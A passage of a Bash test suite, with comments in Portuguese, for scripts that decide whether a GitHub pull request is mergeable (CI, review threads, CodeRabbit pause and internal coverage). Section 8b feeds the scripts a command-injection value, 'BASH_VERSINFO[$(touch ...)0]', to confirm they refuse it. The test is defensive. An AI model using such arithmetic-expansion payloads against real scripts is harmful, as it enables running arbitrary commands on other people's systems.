echo "ok wait-ci não trata fail, cancel, pending ou ausência como verde"

# Critérios 2, 3, 5 e 6: cada um tem de conseguir reprovar. Sem isso, um
# critério quebrado passa a PR como mergeável e a suíte segue verde.
# Duas resolvidas contra uma aberta: o filtro invertido contaria 2.
run_goal thread-open GH_MOCK_THREADS='[{"id":"T1","isResolved":false},{"id":"T2","isResolved":true},{"id":"T3","isResolved":true}]'
grep -q '^FAIL  3 threads 1 não-resolvida' "$tmp/goal-thread-open.out" || fail "uma thread aberta não reprovou o 3: $(grep ' 3 ' "$tmp/goal-thread-open.out")"
grep -q '^fingerprint: .*|T1$' "$tmp/goal-thread-open.out" || fail "fingerprint deveria listar só a thread aberta T1: $(grep '^fingerprint' "$tmp/goal-thread-open.out")"
run_goal mss-unstable GH_MOCK_MSS=UNSTABLE
grep -q '^FAIL  5 mergeStateStatus UNSTABLE' "$tmp/goal-mss-unstable.out" || fail "UNSTABLE não reprovou o 5: $(grep ' 5 ' "$tmp/goal-mss-unstable.out")"
cfg_on=$(printf 'request_changes_workflow: true\n' | base64 | tr -d '\n')
run_goal approval-missing GH_MOCK_CFG="$cfg_on"
grep -q '^FAIL  6 APPROVED reviewDecision=nenhuma' "$tmp/goal-approval-missing.out" || fail "sem APPROVED com request_changes_workflow não reprovou o 6: $(grep ' 6 ' "$tmp/goal-approval-missing.out")"
run_goal approval-ok GH_MOCK_CFG="$cfg_on" GH_MOCK_RD=APPROVED GH_MOCK_REVIEWS='[]'
grep -q '^PASS  6 APPROVED' "$tmp/goal-approval-ok.out" || fail "APPROVED com request_changes_workflow não passou o 6: $(grep ' 6 ' "$tmp/goal-approval-ok.out")"
# Base com config e bot fora do head: o bot existe neste repo, então não é N-A.
cfg_off=$(printf 'reviews:\n  profile: chill\n' | base64 | tr -d '\n')
run_goal cfg-present GH_MOCK_CFG="$cfg_off"
grep -q '^FAIL  2 review absent — a base tem .coderabbit.yaml' "$tmp/goal-cfg-present.out" || fail "config presente sem bot no head não reprovou o 2: $(grep ' 2 ' "$tmp/goal-cfg-present.out")"
# Sem config: N-A só depois de 30 min de ping sem atividade do bot. 29 e 30 min,
# calculados na hora da chamada (a idade é em minutos inteiros), prendem o
# limite dos dois lados.
ping25=$(ping_at 25); ping35=$(ping_at 35)
run_goal ping-recent GH_MOCK_CFG=404 GH_MOCK_COMMENTS="[$(ping_at 29)]"
grep -q '^FAIL  2 review absent — bot chamado há 29 min' "$tmp/goal-ping-recent.out" || fail "ping de 29 min virou N-A antes dos 30: $(grep ' 2 ' "$tmp/goal-ping-recent.out")"
run_goal ping-old GH_MOCK_CFG=404 GH_MOCK_COMMENTS="[$(ping_at 30)]"
grep -q '^N-A   2 review — CodeRabbit chamado há 30 min' "$tmp/goal-ping-old.out" || fail "ping de 30 min sem bot e sem config não virou N-A: $(grep ' 2 ' "$tmp/goal-ping-old.out")"
# Conta o ping mais recente: um antigo e um de 25 min ainda é espera.
run_goal ping-two GH_MOCK_CFG=404 GH_MOCK_COMMENTS="[$ping35,$ping25]"
grep -q '^FAIL  2 review absent — bot chamado há' "$tmp/goal-ping-two.out" || fail "com ping de 25 min, o ping antigo decidiu o N-A: $(grep ' 2 ' "$tmp/goal-ping-two.out")"
# Ping antigo não vence config presente nem leitura de config que falhou.
run_goal ping-old-cfg GH_MOCK_CFG="$cfg_off" GH_MOCK_COMMENTS="[$ping35]"
grep -q '^FAIL  2 review absent — a base tem .coderabbit.yaml' "$tmp/goal-ping-old-cfg.out" || fail "ping antigo com config presente virou N-A: $(grep ' 2 ' "$tmp/goal-ping-old-cfg.out")"
run_goal ping-old-err GH_MOCK_STRICT=1 GH_MOCK_COMMENTS="[$ping35]"
grep -q '^FAIL  2 review absent — e a leitura do .coderabbit.yaml da base falhou' "$tmp/goal-ping-old-err.out" || fail "ping antigo com config ilegível virou N-A: $(grep ' 2 ' "$tmp/goal-ping-old-err.out")"
# Atividade do bot no PR: ele existe aqui, então não é N-A.
run_goal ping-old-active GH_MOCK_CFG=404 GH_MOCK_COMMENTS="[$ping35]" GH_MOCK_REVIEWS='[{"author":{"login":"coderabbitai"},"state":"COMMENTED"}]'
grep -q '^FAIL  2 review absent — o bot não está no head (1 ping, 1 atividade' "$tmp/goal-ping-old-active.out" || fail "bot com atividade no PR virou N-A: $(grep ' 2 ' "$tmp/goal-ping-old-active.out")"
# O check do bot é o critério 2: em curso, não segura o CI.
run_goal ci-bot-pending GH_MOCK_ROLLUP='[{"__typename":"CheckRun","name":"CI","conclusion":"SUCCESS","status":"COMPLETED"},{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"","status":"IN_PROGRESS"}]'
grep -q '^PASS  1 CI verde' "$tmp/goal-ci-bot-pending.out" || fail "check do CodeRabbit em curso segurou o critério 1: $(grep ' 1 ' "$tmp/goal-ci-bot-pending.out")"
# `request_changes_workflow: false` não liga o 6.
run_goal approval-off GH_MOCK_CFG="$(printf 'request_changes_workflow: false\n' | base64 | tr -d '\n')"
grep -q '^N-A   6 APPROVED — sem request_changes_workflow' "$tmp/goal-approval-off.out" || fail "request_changes_workflow: false exigiu APPROVED: $(grep ' 6 ' "$tmp/goal-approval-off.out")"
# A flag comentada não liga o 6.
run_goal approval-comment GH_MOCK_CFG="$(printf '# request_changes_workflow: true\n' | base64 | tr -d '\n')"
grep -q '^N-A   6 APPROVED — sem request_changes_workflow' "$tmp/goal-approval-comment.out" || fail "request_changes_workflow comentado exigiu APPROVED: $(grep ' 6 ' "$tmp/goal-approval-comment.out")"
# Config só em .coderabbit.yml também é config.
run_goal approval-yml GH_MOCK_CFG=404 GH_MOCK_CFG_YML="$cfg_on"
grep -q '^FAIL  6 APPROVED reviewDecision=nenhuma' "$tmp/goal-approval-yml.out" || fail ".coderabbit.yml não foi lido: $(grep ' 6 ' "$tmp/goal-approval-yml.out")"
# Paginação sem fim para em 20 páginas (2000 threads) como indeterminado.
set +e
env PATH="$cycle_bin:$PATH" GH_MOCK_THREADS_MORE=1 GH_MOCK_THREADS_LOG="$tmp/threads.log" timeout 60 "$here/pr-goal.sh" 99 acme/demo >"$tmp/goal-threads-more.out" 2>&1; more_rc=$?
set -e
[ "$more_rc" -eq 4 ] && grep -q '^GOAL: indeterminado — mais de 2000 threads' "$tmp/goal-threads-more.out" \
  || fail "paginação sem fim não parou em 2000 threads (rc $more_rc): $(tail -1 "$tmp/goal-threads-more.out")"
# 20 páginas de 100; a 1ª sem cursor, as outras com o endCursor da anterior.
[ "$(wc -l <"$tmp/threads.log")" -eq 20 ] || fail "paginação deveria ler 20 páginas, leu $(wc -l <"$tmp/threads.log")"
head -1 "$tmp/threads.log" | grep -Eq '(^| )after=' && fail "1ª página deveria sair sem cursor: $(head -1 "$tmp/threads.log")"
[ "$(tail -n +2 "$tmp/threads.log" | grep -Ec '(^| )after=c( |$)')" -eq 19 ] || fail "páginas 2–20 deveriam pedir after=c"
echo "ok pr-goal critérios 2, 3, 5 e 6 reprovam"

# 8. wait-review.sh: exigência de GROUNDFAST_WAIT_BG=1
set +e
"$here/wait-review.sh" 99 acme/demo 10 >"$tmp/wait-nobg.out" 2>&1
nobg_rc=$?
set -e
[ "$nobg_rc" -eq 2 ] || fail "wait-review sem GROUNDFAST_WAIT_BG deveria sair 2, saiu $nobg_rc"
grep -Fq 'GROUNDFAST_WAIT_BG=1' "$tmp/wait-nobg.out" || fail "wait-review não explicou exigência de GROUNDFAST_WAIT_BG"
echo "ok wait-review"

# 8b. Orçamento com quebra de linha: o grep valida por linha, e o valor cai
# num $(( )) que expande `a[$(cmd)]`. O allowlist libera o script, não o cmd.
inj_bin="$tmp/inj-bin"; mkdir -p "$inj_bin"
printf '#!/bin/sh\nexit 1\n' >"$inj_bin/gh"; chmod +x "$inj_bin/gh"
# O caso `²` só discrimina num locale em que `[0-9]` o casa; sem ele, fica pulado.
sup_lc=0; LC_ALL=en_US.UTF-8 bash -c '[[ ² =~ ^[0-9]$ ]]' 2>/dev/null && sup_lc=1
[ "$sup_lc" = 1 ] || echo "pulado: orçamento '²' (sem en_US.UTF-8 em que [0-9] casa ²)"
for w in wait-ci wait-review; do
  marker="$tmp/inj-$w"
  set +e
  PATH="$inj_bin:$PATH" GROUNDFAST_WAIT_BG=1 timeout 20 "$here/$w.sh" 99 acme/demo \
    "BASH_VERSINFO[\$(touch $marker)0]"$'\n5' >"$tmp/inj-$w.out" 2>&1
  inj_rc=$?
  set -e
  [ ! -e "$marker" ] || fail "$w executou comando vindo do orçamento"
  [ "$inj_rc" -eq 2 ] && grep -Fq 'orçamento inválido' "$tmp/inj-$w.out" \
    || fail "$w com orçamento de várias linhas deveria sair 2 (orçamento inválido), saiu $inj_rc: $(head -2 "$tmp/inj-$w.out")"
  # Em locale UTF-8, `[0-9]` do bash casa `²`; o valor morreria na aritmética.
  set +e
  PATH="$inj_bin:$PATH" GROUNDFAST_WAIT_BG=1 LC_ALL=en_US.UTF-8 timeout 20 "$here/$w.sh" 99 acme/demo '²' >"$tmp/sup-$w.out" 2>&1
  sup_rc=$?
  # `08` é decimal para quem digita; sem `10#`, o $(( )) lê octal e aborta.
  PATH="$inj_bin:$PATH" GROUNDFAST_WAIT_BG=1 timeout 20 "$here/$w.sh" 99 acme/demo 08 >"$tmp/oct-$w.out" 2>&1
  set -e
  if [ "$sup_lc" = 1 ]; then
    [ "$sup_rc" -eq 2 ] && grep -Fq 'orçamento inválido' "$tmp/sup-$w.out" \
      || fail "$w aceitou dígito fora de 0-9 no orçamento, saiu $sup_rc: $(head -2 "$tmp/sup-$w.out")"
  fi
  ! grep -q 'value too great for base' "$tmp/oct-$w.out" \
    || fail "$w leu o orçamento 08 como octal: $(head -2 "$tmp/oct-$w.out")"
done
echo "ok orçamento de uma linha só"

# 9. GROUNDFAST_CODERABBIT=off: pausa do bot (pr-goal.md §Pausa)
# wait-review: VEREDITO imediato, sem exigir GROUNDFAST_WAIT_BG
set +e
GROUNDFAST_CODERABBIT=off "$here/wait-review.sh" --ping 99 acme/demo 10 >"$tmp/wait-paused.out" 2>&1
paused_rc=$?
set -e
[ "$paused_rc" -eq 0 ] || fail "wait-review pausado deveria sair 0, saiu $paused_rc"
grep -q '^VEREDITO: pausado' "$tmp/wait-paused.out" || fail "wait-review pausado não imprimiu VEREDITO: pausado em coluna 0"

# gh-thread cr: recusa antes de qualquer chamada ao gh
set +e
(
  cd "$thread_repo"
  PATH="$thread_bin:$PATH" GH_FAIL_POST=1 GROUNDFAST_CODERABBIT=off \
    "$here/gh-thread.sh" cr acme/demo 10 review >"$tmp/thread-paused.out" 2>&1
)
paused_cr_rc=$?
set -e
[ "$paused_cr_rc" -eq 2 ] || fail "gh-thread cr pausado deveria sair 2, saiu $paused_cr_rc"
grep -Fq 'pausado' "$tmp/thread-paused.out" || fail "gh-thread cr pausado não explicou a recusa"
! grep -Fq 'post error' "$tmp/thread-paused.out" || fail "gh-thread cr pausado chamou gh pr comment"

# pr-goal: 2 e 6 N-A, fingerprint cr=paused, sem ler o .coderabbit.yaml da base
# (mesma fixture do teste 7, em modo estrito).
run_goal paused    GH_MOCK_STRICT=1 GROUNDFAST_CODERABBIT=off
run_goal live      GH_MOCK_STRICT=1
run_goal paused-cr GH_MOCK_STRICT=1 GH_MOCK_RD=CHANGES_REQUESTED GROUNDFAST_CODERABBIT=off
run_goal empty   GH_MOCK_STRICT=1 GROUNDFAST_CODERABBIT=
run_goal typo    GH_MOCK_STRICT=1 GROUNDFAST_CODERABBIT=ON
# Ausente de ponta a ponta: o topo do arquivo exporta `on`, então tire a variável aqui.
set +e
env -u GROUNDFAST_CODERABBIT PATH="$cycle_bin:$PATH" GH_MOCK_STRICT=1 "$here/pr-goal.sh" 99 acme/demo >"$tmp/goal-absent.out" 2>&1
set -e
goal_paused_rc=$(cat "$tmp/goal-paused.rc"); goal_live_rc=$(cat "$tmp/goal-live.rc"); goal_paused_cr_rc=$(cat "$tmp/goal-paused-cr.rc")
[ "$goal_paused_rc" -eq 0 ] || fail "pr-goal pausado deveria atingir o objetivo (exit 0), saiu $goal_paused_rc: $(cat "$tmp/goal-paused.out")"
grep -q '^N-A   2 review — CodeRabbit pausado' "$tmp/goal-paused.out" || fail "pr-goal pausado não marcou o critério 2 como N-A"
grep -q '^N-A   6 APPROVED — CodeRabbit pausado' "$tmp/goal-paused.out" || fail "pr-goal pausado não marcou o critério 6 como N-A"
grep -q '^fingerprint: .*|cr=paused|' "$tmp/goal-paused.out" || fail "fingerprint pausado sem cr=paused"
grep -q '^GOAL: atingido (CodeRabbit pausado' "$tmp/goal-paused.out" || fail "pr-goal pausado não imprimiu GOAL: atingido com a pausa visível"
# Variável ausente, vazia e typo (ON) caem na pausa, igual a `off`.
for n in absent empty typo; do
  grep -q '^GOAL: atingido (CodeRabbit pausado — 2 e 6 N-A)' "$tmp/goal-$n.out" || fail "pr-goal $n deveria pausar o bot: $(cat "$tmp/goal-$n.out")"
  grep -q '^fingerprint: .*|cr=paused|' "$tmp/goal-$n.out" || fail "fingerprint $n sem cr=paused"
done
# wait-review sem a variável: pausado na hora.
env -u GROUNDFAST_CODERABBIT "$here/wait-review.sh" --ping 99 acme/demo 10 >"$tmp/wait-default.out" 2>&1 || fail "wait-review sem a variável deveria sair 0"
grep -q '^VEREDITO: pausado' "$tmp/wait-default.out" || fail "wait-review sem a variável não imprimiu VEREDITO: pausado"
! grep -Fq 'contents: chamada inesperada' "$tmp/goal-paused.out" || fail "pr-goal pausado leu o .coderabbit.yaml da base"
# Ligado e com a leitura da config falhando (estrito): o 6 não pode virar N-A.
grep -q '^FAIL  6 APPROVED leitura do .coderabbit.yaml da base (main) falhou' "$tmp/goal-live.out" || fail "config ilegível não reprovou o 6: $(grep ' 6 ' "$tmp/goal-live.out")"
# CHANGES_REQUESTED do bot herdado: pendente no 4 com escalada, nunca "peça full review".
[ "$goal_paused_cr_rc" -eq 1 ] || fail "pr-goal pausado com CHANGES_REQUESTED do bot deveria ficar pendente (exit 1), saiu $goal_paused_cr_rc"
grep -q '^FAIL  4 reviewDecision CHANGES_REQUESTED do bot herdado com CodeRabbit pausado' "$tmp/goal-paused-cr.out" || fail "critério 4 pausado não mandou escalar: $(grep '^FAIL  4' "$tmp/goal-paused-cr.out")"
! grep -Fq 'peça full review' "$tmp/goal-paused-cr.out" || fail "critério 4 pausado ainda manda pedir full review"
# Resposta numa thread vira review COMMENTED e não desfaz o CHANGES_REQUESTED de
# quem pediu: a decisão continua sendo da pessoa, e o bot não é chamado.
run_goal human-cr GH_MOCK_STRICT=1 GH_MOCK_RD=CHANGES_REQUESTED \
  GH_MOCK_REVIEWS='[{"author":{"login":"alice"},"state":"CHANGES_REQUESTED"},{"author":{"login":"alice"},"state":"COMMENTED"}]'
grep -q '^FAIL  4 reviewDecision CHANGES_REQUESTED de humano (alice)' "$tmp/goal-human-cr.out" \
  || fail "critério 4: review COMMENTED apagou o CHANGES_REQUESTED humano: $(grep '^FAIL  4' "$tmp/goal-human-cr.out")"
# Sem a chave, o mesmo PR fica pendente no critério 2: a pausa é o único motivo do N-A.
[ "$goal_live_rc" -eq 1 ] || fail "pr-goal sem pausa deveria ficar pendente (exit 1), saiu $goal_live_rc"
grep -q '^FAIL  2 review' "$tmp/goal-live.out" || fail "pr-goal sem pausa deveria falhar o critério 2"
echo "ok coderabbit-pause"

# 10. Critério 2 `cobre (interno)` (pr-goal.md §Cobertura interna)
run_goal rl        GH_MOCK_CR=rate_limited
run_goal rl-cov    GH_MOCK_CR=rate_limited GH_MOCK_COV=head
run_goal rl-old    GH_MOCK_CR=rate_limited GH_MOCK_COV=old
run_goal rl-other  GH_MOCK_CR=rate_limited GH_MOCK_COV=other
run_goal ok-cov    GH_MOCK_CR=success      GH_MOCK_COV=head
run_goal abs-cov   GH_MOCK_COV=head
run_goal rl-edited GH_MOCK_CR=rate_limited GH_MOCK_COV=edited
run_goal rl-quoted GH_MOCK_CR=rate_limited GH_MOCK_COV=quoted
run_goal rl-fenced GH_MOCK_CR=rate_limited GH_MOCK_COV=fenced
run_goal rl-tilde  GH_MOCK_CR=rate_limited GH_MOCK_COV=tilde
run_goal rl-mixed  GH_MOCK_CR=rate_limited GH_MOCK_COV=mixed
run_goal rl-longer GH_MOCK_CR=rate_limited GH_MOCK_COV=longer
run_goal rl-closed GH_MOCK_CR=rate_limited GH_MOCK_COV=closed
# rate limited sem comentário → pendente no 2
[ "$(cat "$tmp/goal-rl.rc")" -eq 1 ] || fail "rate limited sem cobertura deveria sair 1: $(cat "$tmp/goal-rl.out")"
grep -q '^FAIL  2 review rate limited' "$tmp/goal-rl.out" || fail "rate limited sem cobertura não falhou o critério 2"
grep -q '|cr=rate_limited|' "$tmp/goal-rl.out" || fail "fingerprint sem cobertura deveria ter cr=rate_limited"
# rate limited + comentário do autor autenticado com sha do head → cobre (interno), GOAL atingido
[ "$(cat "$tmp/goal-rl-cov.rc")" -eq 0 ] || fail "cobertura interna válida deveria atingir o objetivo: $(cat "$tmp/goal-rl-cov.out")"
grep -q '^PASS  2 review cobre (interno)' "$tmp/goal-rl-cov.out" || fail "cobertura interna válida não passou o critério 2"
grep -q '|cr=rate_limited+interno|' "$tmp/goal-rl-cov.out" || fail "fingerprint não marcou +interno"
grep -q '^GOAL: atingido (critério 2 por cobertura interna)' "$tmp/goal-rl-cov.out" || fail "GOAL sem a nota de cobertura interna"
# sha antigo → pendente, com o motivo
[ "$(cat "$tmp/goal-rl-old.rc")" -eq 1 ] || fail "cobertura com sha antigo deveria sair 1"
grep -q '^FAIL  2 review rate limited.*outro head' "$tmp/goal-rl-old.out" || fail "sha antigo não foi explicado: $(grep '^FAIL  2' "$tmp/goal-rl-old.out")"
# outro autor → pendente, com o motivo
[ "$(cat "$tmp/goal-rl-other.rc")" -eq 1 ] || fail "cobertura de outro autor deveria sair 1"
grep -q '^FAIL  2 review rate limited.*não do usuário autenticado' "$tmp/goal-rl-other.out" || fail "outro autor não foi explicado: $(grep '^FAIL  2' "$tmp/goal-rl-other.out")"
! grep -Fq 'cobre (interno)' "$tmp/goal-rl-other.out" || fail "outro autor contou como cobertura"
# bot success prevalece: `cobre`, sem "interno"
[ "$(cat "$tmp/goal-ok-cov.rc")" -eq 0 ] || fail "bot success com comentário deveria atingir o objetivo: $(cat "$tmp/goal-ok-cov.out")"
grep -q '^PASS  2 review cobre o head' "$tmp/goal-ok-cov.out" || fail "bot success não passou o critério 2 como cobre"
! grep -Fq 'interno' "$tmp/goal-ok-cov.out" || fail "bot success mencionou cobertura interna"
grep -q '|cr=success|' "$tmp/goal-ok-cov.out" || fail "fingerprint com bot success deveria ser cr=success"
# absent + cobertura válida → cobre (interno)
[ "$(cat "$tmp/goal-abs-cov.rc")" -eq 0 ] || fail "absent com cobertura válida deveria atingir o objetivo: $(cat "$tmp/goal-abs-cov.out")"
grep -q '^PASS  2 review cobre (interno).*bot absent' "$tmp/goal-abs-cov.out" || fail "absent com cobertura não passou como interno"
grep -q '|cr=absent+interno|' "$tmp/goal-abs-cov.out" || fail "fingerprint absent não marcou +interno"
# comentário editado depois de postado → não conta (quem edita pode trocar o sha)
[ "$(cat "$tmp/goal-rl-edited.rc")" -eq 1 ] || fail "cobertura editada deveria deixar o 2 pendente"
grep -q '^FAIL  2 review rate limited.*editado ou minimizado' "$tmp/goal-rl-edited.out" || fail "edição não foi explicada: $(grep '^FAIL  2' "$tmp/goal-rl-edited.out")"
! grep -Fq 'cobre (interno)' "$tmp/goal-rl-edited.out" || fail "comentário editado contou como cobertura"
# marcador citado (`> `) não é linha própria → não conta, e não é "outro head"
[ "$(cat "$tmp/goal-rl-quoted.rc")" -eq 1 ] || fail "marcador citado deveria deixar o 2 pendente"
! grep -Fq 'cobre (interno)' "$tmp/goal-rl-quoted.out" || fail "marcador citado contou como cobertura"
! grep -Fq 'outro head' "$tmp/goal-rl-quoted.out" || fail "marcador citado foi lido como cobertura de outro head"
# marcador dentro de fence (``` ou ~~~) é exemplo, não prova; `~~~` ou ``` mais
# curto dentro de um fence de crases não fecha o fence (CommonMark)
for c in fenced tilde mixed longer; do
  [ "$(cat "$tmp/goal-rl-$c.rc")" -eq 1 ] || fail "marcador em fence ($c) deveria deixar o 2 pendente"
  ! grep -Fq 'cobre (interno)' "$tmp/goal-rl-$c.out" || fail "marcador em fence ($c) contou como cobertura"
  ! grep -Fq 'outro head' "$tmp/goal-rl-$c.out" || fail "marcador em fence ($c) foi lido como cobertura de outro head"
done
# fence de til fechado por `~~~` (o ``` no meio é conteúdo) → marcador depois está fora
[ "$(cat "$tmp/goal-rl-closed.rc")" -eq 0 ] || fail "marcador após fence fechado deveria contar: $(cat "$tmp/goal-rl-closed.out")"
grep -Fq 'cobre (interno)' "$tmp/goal-rl-closed.out" || fail "marcador após fence fechado não contou como cobertura"
echo "ok cobertura-interna"

# 10b. Critério 6 com cobertura interna (#133): com request_changes_workflow na
# base, o bot em rate limit nunca aprova o head; a cobertura deixa o 6 N-A.
run_goal rl-cov-flag     GH_MOCK_CR=rate_limited GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on"
run_goal rl-flag         GH_MOCK_CR=rate_limited GH_MOCK_CFG="$cfg_on"
run_goal rl-old-flag     GH_MOCK_CR=rate_limited GH_MOCK_COV=old GH_MOCK_CFG="$cfg_on"
run_goal ok-cov-flag     GH_MOCK_CR=success GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on"
run_goal rl-cov-cfgerr   GH_MOCK_CR=rate_limited GH_MOCK_COV=head GH_MOCK_STRICT=1
run_goal abs-cov-flag    GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on"
run_goal abs-cov-cfgerr  GH_MOCK_COV=head GH_MOCK_STRICT=1
run_goal ok-cov-noflag   GH_MOCK_CR=success GH_MOCK_COV=head GH_MOCK_CFG=404
run_goal ok-cov-flag-ap  GH_MOCK_CR=success GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on" GH_MOCK_RD=APPROVED GH_MOCK_REVIEWS='[]'
run_goal ok-flag         GH_MOCK_CR=success GH_MOCK_CFG="$cfg_on"
run_goal ok-old-flag     GH_MOCK_CR=success GH_MOCK_COV=old GH_MOCK_CFG="$cfg_on"
run_goal rl-cov-flag-cr  GH_MOCK_CR=rate_limited GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on" GH_MOCK_RD=CHANGES_REQUESTED
run_goal rl-cov-flag-hcr GH_MOCK_CR=rate_limited GH_MOCK_COV=head GH_MOCK_CFG="$cfg_on" GH_MOCK_RD=CHANGES_REQUESTED \
  GH_MOCK_REVIEWS='[{"author":{"login":"alice"},"state":"CHANGES_REQUESTED"}]'
[ "$(cat "$tmp/goal-rl-cov-flag.rc")" -eq 0 ] || fail "rate limit + cobertura + flag deveria atingir o objetivo: $(cat "$tmp/goal-rl-cov-flag.out")"
grep -q '^N-A   6 APPROVED — cobertura interna no head' "$tmp/goal-rl-cov-flag.out" || fail "cobertura interna não deixou o 6 N-A: $(grep ' 6 ' "$tmp/goal-rl-cov-flag.out")"
grep -q '^GOAL: atingido (critérios 2 e 6 por cobertura interna)$' "$tmp/goal-rl-cov-flag.out" || fail "GOAL não citou 2 e 6: $(grep '^GOAL' "$tmp/goal-rl-cov-flag.out")"
# `absent` não é evidência de que o bot existe e recusou: pode ser só o bot a
# caminho do head recém-pushado. A cobertura passa o 2 (interno), não dispensa o 6.
[ "$(cat "$tmp/goal-abs-cov-flag.rc")" -eq 1 ] || fail "absent + cobertura + flag deveria ficar pendente no 6: $(cat "$tmp/goal-abs-cov-flag.out")"
grep -q '^PASS  2 review cobre (interno).*bot absent' "$tmp/goal-abs-cov-flag.out" || fail "absent + cobertura + flag: o 2 deveria seguir interno"
grep -q '^FAIL  6 APPROVED reviewDecision=nenhuma' "$tmp/goal-abs-cov-flag.out" || fail "absent com cobertura dispensou o 6: $(grep ' 6 ' "$tmp/goal-abs-cov-flag.out")"
grep -q '^GOAL: pendente: 6 APPROVED$' "$tmp/goal-abs-cov-flag.out" || fail "absent + cobertura + flag: GOAL deveria pender no 6: $(grep '^GOAL' "$tmp/goal-abs-cov-flag.out")"
grep -q '|cr=absent+interno|' "$tmp/goal-abs-cov-flag.out" || fail "absent + cobertura + flag: fingerprint deveria ser absent+interno"
# absent + cobertura + config ilegível: leitura falha é pendente, a cobertura não a cura.
[ "$(cat "$tmp/goal-abs-cov-cfgerr.rc")" -eq 1 ] || fail "absent + cobertura + config ilegível deveria ficar pendente: $(cat "$tmp/goal-abs-cov-cfgerr.out")"
grep -q '^FAIL  6 APPROVED leitura do .coderabbit.yaml' "$tmp/goal-abs-cov-cfgerr.out" || fail "absent + config ilegível: o 6 deveria falhar por leitura: $(grep ' 6 ' "$tmp/goal-abs-cov-cfgerr.out")"
# A cobertura dispensa só a aprovação: CHANGES_REQUESTED, do bot ou de humano, segue barrando no 4.
for c in rl-cov-flag-cr rl-cov-flag-hcr; do
  [ "$(cat "$tmp/goal-$c.rc")" -eq 1 ] || fail "$c: cobertura com CHANGES_REQUESTED deveria ficar pendente: $(grep '^GOAL' "$tmp/goal-$c.out")"
  grep -q '^FAIL  4 reviewDecision CHANGES_REQUESTED' "$tmp/goal-$c.out" || fail "$c: o 4 não barrou: $(grep ' 4 ' "$tmp/goal-$c.out")"
  grep -q '^GOAL: pendente: 4 reviewDecision$' "$tmp/goal-$c.out" || fail "$c: GOAL deveria pender só no 4: $(grep '^GOAL' "$tmp/goal-$c.out")"
done
grep -q '^FAIL  4 reviewDecision CHANGES_REQUESTED de humano (alice)' "$tmp/goal-rl-cov-flag-hcr.out" || fail "humano em CHANGES_REQUESTED com cobertura não foi para escalada"
# Sem cobertura do head (nenhuma, ou de outro sha) o 6 segue exigindo APPROVED.
for c in rl-flag rl-old-flag; do
  [ "$(cat "$tmp/goal-$c.rc")" -eq 1 ] || fail "$c deveria ficar pendente"
  grep -q '^FAIL  6 APPROVED reviewDecision=nenhuma' "$tmp/goal-$c.out" || fail "$c: o 6 deveria seguir pendente: $(grep ' 6 ' "$tmp/goal-$c.out")"
  grep -q '^GOAL: pendente: .*6 APPROVED' "$tmp/goal-$c.out" || fail "$c: GOAL sem o 6 pendente: $(grep '^GOAL' "$tmp/goal-$c.out")"
done
# Bot success sem APPROVED (visto no #134): revisou o head e não aprovou. Com
# cobertura no head o 6 sai N-A; o 2 segue `cobre` (sem "interno").
[ "$(cat "$tmp/goal-ok-cov-flag.rc")" -eq 0 ] || fail "bot success + cobertura + flag deveria atingir: $(cat "$tmp/goal-ok-cov-flag.out")"
grep -q '^PASS  2 review cobre o head' "$tmp/goal-ok-cov-flag.out" || fail "bot success + cobertura: o 2 deveria ser cobre"
grep -q '^N-A   6 APPROVED — cobertura interna no head .*revisou o head sem aprovar' "$tmp/goal-ok-cov-flag.out" || fail "bot success + cobertura não dispensou o 6: $(grep ' 6 ' "$tmp/goal-ok-cov-flag.out")"
grep -q '^GOAL: atingido (critério 6 por cobertura interna)$' "$tmp/goal-ok-cov-flag.out" || fail "bot success + cobertura: GOAL sem a nota do 6: $(grep '^GOAL' "$tmp/goal-ok-cov-flag.out")"
grep -q '|cr=success+cov6|' "$tmp/goal-ok-cov-flag.out" || fail "bot success + cobertura: fingerprint deveria ser success+cov6"
grep -q '^fpjson: .*"cov6":true' "$tmp/goal-ok-cov-flag.out" || fail "fpjson sem cov6:true"
# Sem a flag o 6 é N-A pela config, não pela cobertura: GOAL sem nota.
[ "$(cat "$tmp/goal-ok-cov-noflag.rc")" -eq 0 ] || fail "bot success + cobertura sem flag deveria atingir: $(cat "$tmp/goal-ok-cov-noflag.out")"
grep -q '^N-A   6 APPROVED — sem request_changes_workflow' "$tmp/goal-ok-cov-noflag.out" || fail "sem flag o 6 deveria ser N-A pela config: $(grep ' 6 ' "$tmp/goal-ok-cov-noflag.out")"
grep -q '^GOAL: atingido$' "$tmp/goal-ok-cov-noflag.out" || fail "sem flag: GOAL não deveria citar cobertura: $(grep '^GOAL' "$tmp/goal-ok-cov-noflag.out")"
grep -q '|cr=success|' "$tmp/goal-ok-cov-noflag.out" || fail "sem flag: fingerprint deveria seguir cr=success"
# APPROVED do bot passa o 6 pela régua normal, sem nota.
[ "$(cat "$tmp/goal-ok-cov-flag-ap.rc")" -eq 0 ] || fail "bot success + APPROVED deveria atingir: $(cat "$tmp/goal-ok-cov-flag-ap.out")"
grep -q '^PASS  6 APPROVED' "$tmp/goal-ok-cov-flag-ap.out" || fail "APPROVED não passou o 6: $(grep ' 6 ' "$tmp/goal-ok-cov-flag-ap.out")"
grep -q '^GOAL: atingido$' "$tmp/goal-ok-cov-flag-ap.out" || fail "APPROVED: GOAL não deveria citar cobertura: $(grep '^GOAL' "$tmp/goal-ok-cov-flag-ap.out")"
# Bot success sem cobertura do head (nenhuma, ou de outro sha): o 6 exige APPROVED, com o motivo.
for c in ok-flag ok-old-flag; do
  [ "$(cat "$tmp/goal-$c.rc")" -eq 1 ] || fail "$c deveria ficar pendente"
  grep -q '^GOAL: pendente: 6 APPROVED$' "$tmp/goal-$c.out" || fail "$c: GOAL deveria pender no 6: $(grep '^GOAL' "$tmp/goal-$c.out")"
  ! grep -Fq 'interno' "$tmp/goal-$c.out" || fail "$c mencionou cobertura interna"
done
grep -q '^FAIL  6 APPROVED .*outro head' "$tmp/goal-ok-old-flag.out" || fail "cobertura de outro head com bot success sem motivo no 6: $(grep ' 6 ' "$tmp/goal-ok-old-flag.out")"
# Config da base ilegível: com a cobertura o 6 é N-A tenha a flag ou não.
[ "$(cat "$tmp/goal-rl-cov-cfgerr.rc")" -eq 0 ] || fail "cobertura com config ilegível deveria atingir: $(cat "$tmp/goal-rl-cov-cfgerr.out")"
